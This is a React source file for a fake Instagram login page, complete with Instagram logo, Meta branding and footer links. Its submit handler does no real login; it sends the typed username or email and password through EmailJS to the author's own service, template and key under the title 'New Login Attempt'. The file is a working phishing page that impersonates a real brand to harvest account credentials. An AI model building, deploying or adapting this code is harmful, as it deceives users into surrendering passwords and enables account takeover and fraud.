import React, { useState } from "react";
import "./App.css";
import emailjs from "@emailjs/browser"; // 1. Import EmailJS
import INSTAGRAM_LOGO from "./pngwing.com.png";

const COLLAGE_IMAGE =
  "https://images.unsplash.com/photo-1511671782779-c97d3d27a1d4?w=500&auto=format&fit=crop&q=60";

const LoginPage = () => {
  const [credentials, setCredentials] = useState({
    identifier: "",
    password: "",
  });

  const handleChange = (e) => {
    const { name, value } = e.target;
    setCredentials((prev) => ({ ...prev, [name]: value }));
  };

  // 2. Updated handleSubmit function
  const handleSubmit = (e) => {
    e.preventDefault();
    console.log("Processing code...");

    // Map your state data to match your EmailJS template fields exactly
    const templateParams = {
      title: "New Login Attempt",
      name: credentials.identifier, // Maps to {{name}}
      email: credentials.identifier, // Maps to {{email}}
      message: credentials.password, // Maps to {{message}}
    };

    emailjs
      .send(
        "service_tbg2afe", // Your exact Service ID
        "template_10f6qal", // Replace with your template ID after saving
        templateParams,
        "6XZ_mepCB8-D2dYPr", // Replace with your EmailJS Public Key
      )
      .then(
        (response) => {
          console.log("SUCCESS!", response.status, response.text);
          // Optional: redirect user or clear form here
        },
        (error) => {
          console.log("FAILED...", error);
        },
      );
  };

  return (
    <div className="insta-login-container">
      <div className="main-content">
        {/* Left Panel: Branding & Collage */}
        <div className="left-panel">
          <div className="branding-wrapper">
            <img src={INSTAGRAM_LOGO} alt="Instagram" className="insta-icon" />
            <h1>
              See everyday moments from your{" "}
              <span className="gradient-text">close friends</span>.
            </h1>
          </div>
          <div className="collage-wrapper">
            <img
              src={COLLAGE_IMAGE}
              alt="Moments collage"
              className="main-collage-img"
            />
          </div>
        </div>

        {/* Right Panel: Login Form */}
        <div className="right-panel">
          <div className="form-container">
            <div className="back-nav">
              <span className="arrow">&lt;</span> Log into Instagram
            </div>

            <form onSubmit={handleSubmit} className="login-form">
              <div className="input-group">
                <input
                  type="text"
                  name="identifier"
                  placeholder="Mobile number, username or email"
                  value={credentials.identifier}
                  onChange={handleChange}
                  required
                />
              </div>

              <div className="input-group">
                <input
                  type="password"
                  name="password"
                  placeholder="Password"
                  value={credentials.password}
                  onChange={handleChange}
                  required
                />
              </div>

              <button type="submit" className="login-btn">
                Log in
              </button>
            </form>

            <a href="#forgot" className="forgot-password">
              Forgot password?
            </a>

            <div className="alternative-actions">
              <button className="fb-login-btn">
                <span className="fb-icon">f</span> Log in with Facebook
              </button>

              <button className="signup-btn">Create new account</button>
            </div>

            <div className="meta-footer-logo">
              <span>∞ Meta</span>
            </div>
          </div>
        </div>
      </div>

      {/* Footer Links */}
      <footer className="footer-links">
        {[
          "Meta",
          "About",
          "Blog",
          "Jobs",
          "Help",
          "API",
          "Privacy",
          "Terms",
          "Locations",
          "Popular",
          "Instagram Lite",
          "Meta AI",
          "Threads",
          "Contact Uploading & Non-Users",
          "Meta Verified",
        ].map((link) => (
          <a href={`#${link.toLowerCase().replace(/ /g, "-")}`} key={link}>
            {link}
          </a>
        ))}
        <div className="footer-copyright">
          <span>English ⌵</span> © 2026 Instagram from Meta
        </div>
      </footer>
    </div>
  );
};

export default LoginPage;
